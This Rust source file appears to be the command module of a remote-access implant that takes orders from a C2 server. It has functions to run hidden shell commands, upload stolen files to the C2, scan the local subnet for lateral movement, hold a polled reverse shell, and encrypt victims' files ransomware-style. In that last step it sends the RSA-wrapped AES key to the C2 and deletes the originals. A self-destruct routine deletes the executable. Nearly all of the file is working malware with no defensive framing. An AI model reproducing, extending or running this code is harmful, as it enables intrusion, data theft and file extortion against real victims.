use std::io::{Read, BufRead, BufReader, Write};
use log::{error, warn, info};
use std::net::TcpStream;
use std::process::{Command, Stdio};
use std::thread;
use std::time::Duration;
use std::fs;
use std::path::Path;

#[cfg(windows)]
use std::os::windows::process::CommandExt;

use md5::{Md5, Digest};

use crate::comms::C2Client;
use serde::Deserialize;

#[derive(Deserialize)]
struct SpecialCommand {
    #[serde(rename = "type")]
    cmd_type: String,
    args: serde_json::Value,
}

/// Execute a shell command and return its output.
pub fn exec_command(cmd_str: &str) -> String {
    let shell = if cfg!(target_os = "windows") {
        ("cmd.exe", "/C")
    } else {
        ("/bin/sh", "-c")
    };

    let mut command = Command::new(shell.0);
    command.arg(shell.1).arg(cmd_str);

    #[cfg(windows)]
    command.creation_flags(0x08000000); // CREATE_NO_WINDOW

    match command.output() {
        Ok(output) => {
            let stdout = String::from_utf8_lossy(&output.stdout);
            let stderr = String::from_utf8_lossy(&output.stderr);
            format!("{}{}", stdout, stderr)
        }
        Err(e) => format!("[!] exec failed: {}", e),
    }
}

/// Exfiltrate a file: read it, compute MD5, and upload to C2.
pub fn exfil_file(client: &C2Client, agent_id: &str, remote_path: &str) {
    let path = Path::new(remote_path);
    if !path.exists() {
        let _ = client.shell_put_output(agent_id, &format!("[!] exfil: file not found: {}\n", remote_path));
        return;
    }

    match fs::read(path) {
        Ok(data) => {
            let hash = format!("{:x}", Md5::digest(&data));
            let filename = path.file_name()
                .map(|f| f.to_string_lossy().to_string())
                .unwrap_or_else(|| "unknown".to_string());

            match client.exfil_file(agent_id, &filename, data, &hash) {
                Ok(_) => {
                    let _ = client.shell_put_output(agent_id, &format!("[+] Exfiltrated {} (MD5: {})\n", filename, hash));
                }
                Err(e) => {
                    let _ = client.shell_put_output(agent_id, &format!("[!] Exfil upload failed: {}\n", e));
                }
            }
        }
        Err(e) => {
            let _ = client.shell_put_output(agent_id, &format!("[!] Exfil read failed: {}\n", e));
        }
    }
}

/// TCP connect scanner for pivot operations.
pub fn pivot_scan(subnet: &str) -> Vec<String> {
    let common_ports = [22, 80, 135, 443, 445, 3389, 8080];
    let mut results = Vec::new();

    let prefix = if subnet == "auto" {
        // Simple auto-discovery: try to find current IP
        "192.168.1".to_string() // Fallback
    } else {
        let base = if subnet.contains('/') {
            subnet.split('/').next().unwrap_or(subnet)
        } else {
            subnet
        };
        let octets: Vec<&str> = base.split('.').collect();
        if octets.len() < 3 {
             return vec!["[!] Invalid subnet format".to_string()];
        }
        format!("{}.{}.{}", octets[0], octets[1], octets[2])
    };

    info!("Starting pivot scan on {}.0/24", prefix);

    let mut handles = Vec::new();
    for host in 1..=254 {
        let ip_prefix = prefix.clone();
        let handle = thread::spawn(move || {
            let mut found = Vec::new();
            let ip = format!("{}.{}", ip_prefix, host);
            for port in &common_ports {
                let addr = format!("{}:{}", ip, port);
                if let Ok(addr_parsed) = addr.parse::<std::net::SocketAddr>() {
                    if let Ok(_stream) = TcpStream::connect_timeout(&addr_parsed, Duration::from_millis(150)) {
                        found.push(format!("{}:{} OPEN", ip, port));
                    }
                }
            }
            found
        });
        handles.push(handle);
        
        // limit parallelism to avoid OS resource exhaustion
        if handles.len() >= 50 {
            for h in handles.drain(..) {
                if let Ok(res) = h.join() {
                    results.extend(res);
                }
            }
        }
    }
    
    for h in handles {
        if let Ok(res) = h.join() {
            results.extend(res);
        }
    }

    results
}

/// Start an interactive shell session, communicating with C2 via polling.
pub fn shell_session(client: &C2Client, agent_id: &str, enc_key: &[u8; 32]) {
    let shell_exe = if cfg!(target_os = "windows") {
        "cmd.exe"
    } else {
        "/bin/sh"
    };

    let mut command = Command::new(shell_exe);
    command.stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    #[cfg(windows)]
    command.creation_flags(0x08000000); // CREATE_NO_WINDOW

    let mut child = match command.spawn()
    {
        Ok(c) => c,
        Err(e) => {
            let _ = client.shell_put_output(agent_id, &format!("[!] Failed to spawn shell: {}\n", e));
            return;
        }
    };

    let stdout = child.stdout.take().unwrap();
    let stderr = child.stderr.take().unwrap();

    // Clone client info for threads
    let agent_out = agent_id.to_string();
    let base_url_out = client.base_url_clone();

    // Stdout reader thread
    let out_handle = thread::spawn(move || {
        let mut reader = stdout;
        let out_client = C2Client::with_url(&base_url_out);
        let mut buffer = [0u8; 4096];
        while let Ok(n) = reader.read(&mut buffer) {
            if n == 0 { break; }
            let s = String::from_utf8_lossy(&buffer[..n]).to_string();
            let _ = out_client.shell_put_output(&agent_out, &s);
        }
    });

    // Stderr reader thread
    let agent_err = agent_id.to_string();
    let base_url_err = client.base_url_clone();
    let err_handle = thread::spawn(move || {
        let mut reader = stderr;
        let err_client = C2Client::with_url(&base_url_err);
        let mut buffer = [0u8; 4096];
        while let Ok(n) = reader.read(&mut buffer) {
            if n == 0 { break; }
            let s = String::from_utf8_lossy(&buffer[..n]).to_string();
            let _ = err_client.shell_put_output(&agent_err, &s);
        }
    });

    let _ = client.shell_put_output(agent_id, &format!("[+] Shell session established. ({})\n", shell_exe));

    // Input polling loop: take stdin out of child to avoid double-borrow
    let mut stdin = child.stdin.take().unwrap();
    loop {
        match client.shell_get_cmd(agent_id) {
            Ok(cmd) if cmd == "exit" => break,
            Ok(cmd) if !cmd.is_empty() => {
                // Try parsing as special command ritual
                if let Ok(ritual) = serde_json::from_str::<SpecialCommand>(&cmd) {
                    match ritual.cmd_type.as_str() {
                        "exfil" => {
                            if let Some(path) = ritual.args.as_str() {
                                exfil_file(client, agent_id, path);
                            }
                        }
                        "upload" => {
                            if let Some(args) = ritual.args.as_object() {
                                let local = args.get("local").and_then(|v| v.as_str()).unwrap_or("");
                                let remote = args.get("remote").and_then(|v| v.as_str()).unwrap_or("");
                                if !local.is_empty() && !remote.is_empty() {
                                    let mut final_remote = remote.to_string();
                                    let remote_path = Path::new(remote);
                                    if remote_path.is_dir() {
                                        let sep = if cfg!(target_os = "windows") { "\\" } else { "/" };
                                        final_remote = format!("{}{}{}", remote.trim_end_matches(&['/', '\\']), sep, local);
                                    }

                                    match client.download_file(local, &final_remote) {
                                        Ok(_) => { let _ = client.shell_put_output(agent_id, &format!("[+] Uploaded {} to {}\n", local, final_remote)); }
                                        Err(e) => { let _ = client.shell_put_output(agent_id, &format!("[!] Upload failed: {}\n", e)); }
                                    }
                                } else {
                                    let _ = client.shell_put_output(agent_id, "[!] Upload failed: missing local/remote arguments.\n");
                                }
                            } else {
                                let _ = client.shell_put_output(agent_id, "[!] Upload failed: invalid ritual arguments.\n");
                            }
                        }
                        "crypt" => {
                            if let Some(path) = ritual.args.as_str() {
                                ex_crypt_file(client, agent_id, path, enc_key);
                            } else {
                                let _ = client.shell_put_output(agent_id, "[!] Crypt failed: missing path argument.\n");
                            }
                        }
                        "pivot_scan" => {
                            let results = pivot_scan("auto");
                            let _ = client.send_pivot_result(agent_id, "auto", results.clone());
                            let output = results.join("\n");
                            let _ = client.shell_put_output(agent_id, &format!("[PIVOT RESULTS]\n{}\n", output));
                        }
                        "delete" => {
                            let _ = client.shell_put_output(agent_id, "[*] Self-Destruct initialized.\n");
                            self_destruct();
                        }
                        _ => {
                            let _ = client.shell_put_output(agent_id, &format!("[?] Unknown Ritual: {}\n", ritual.cmd_type));
                        }
                    }
                } else {
                    // Regular shell command
                    let _ = writeln!(stdin, "{}", cmd);
                    let _ = stdin.flush();
                }
            }
            _ => {}
        }
        thread::sleep(Duration::from_millis(2000));

        // Check if process is still alive
        if let Ok(Some(_)) = child.try_wait() {
            break;
        }
    }

    // Cleanup
    let _ = child.kill();
    let _ = child.wait();
    let _ = out_handle.join();
    let _ = err_handle.join();
    let _ = client.shell_put_output(agent_id, "\n[*] Session closed by agent.\n");
}

/// Encrypt a file using a random AES-256 key, then encrypt that key with the C2 Public Key.
pub fn ex_crypt_file(client: &C2Client, agent_id: &str, path: &str, _key: &[u8; 32]) {
    // 1. Check for C2 Public Key
    let c2_pub_key = {
        let key_lock = client.c2_public_key.lock().unwrap();
        key_lock.clone()
    };
    
    if c2_pub_key.is_none() {
        let _ = client.shell_put_output(agent_id, "[!] Crypt failed: C2 Public Key not available. Agent needs to re-register.\n");
        return;
    }
    let pub_key_pem = c2_pub_key.unwrap();

    // 2. Read File
    let data = match fs::read(path) {
        Ok(d) => d,
        Err(e) => {
            let _ = client.shell_put_output(agent_id, &format!("[!] Crypt read failed: {}\n", e));
            return;
        }
    };

    // 3. Generate Random AES Key
    let aes_key = crate::crypto::generate_aes_key();

    // 4. Encrypt File with AES
    match crate::crypto::aes_encrypt(&aes_key, &data) {
        Ok(encrypted_data) => {
            let enc_path = format!("{}.encrypted", path);
            if let Err(e) = fs::write(&enc_path, encrypted_data) {
                let _ = client.shell_put_output(agent_id, &format!("[!] Crypt write failed: {}\n", e));
                return;
            }
            
            // 5. Encrypt AES Key with RSA
            match crate::crypto::rsa_encrypt(&pub_key_pem, &aes_key) {
                Ok(enc_aes_key) => {
                    use base64::{Engine as _, engine::general_purpose};
                    let enc_key_b64 = general_purpose::STANDARD.encode(enc_aes_key);
                    
                    // 6. Report to C2
                    match client.send_encrypt_result(agent_id, path, &enc_key_b64) {
                        Ok(_) => {
                            let _ = fs::remove_file(path);
                            let _ = client.shell_put_output(agent_id, &format!("[+] Encrypted {}. Key reported to C2. Original removed.\n", path));
                        }
                        Err(e) => {
                            let _ = client.shell_put_output(agent_id, &format!("[!] Key reporting failed: {}. File encrypted but key lost!\n", e));
                        }
                    }
                }
                Err(e) => {
                    let _ = client.shell_put_output(agent_id, &format!("[!] RSA encryption failed: {}\n", e));
                }
            }
        }
        Err(e) => {
            let _ = client.shell_put_output(agent_id, &format!("[!] AES encryption failed: {}\n", e));
        }
    }
}

/// Encrypt a file using AES-256-GCM.
pub fn crypt_file(path: &str, key: &[u8; 32]) {
    let data = match fs::read(path) {
        Ok(d) => d,
        Err(e) => {
            error!("[!] crypt read failed: {}", e);
            return;
        }
    };

    match crate::crypto::aes_encrypt(key, &data) {
        Ok(encrypted) => {
            let enc_path = format!("{}.encrypted", path);
            if let Err(e) = fs::write(&enc_path, encrypted) {
                error!("[!] crypt write failed: {}", e);
            } else {
                // Remove original
                let _ = fs::remove_file(path);
            }
        }
        Err(e) => error!("[!] crypt encrypt failed: {}", e),
    }
}

/// Self-destruct: Delete agent executable and exit.
fn self_destruct() {
    if let Ok(exe) = std::env::current_exe() {
        let _ = fs::remove_file(exe);
    }
    std::process::exit(0);
}
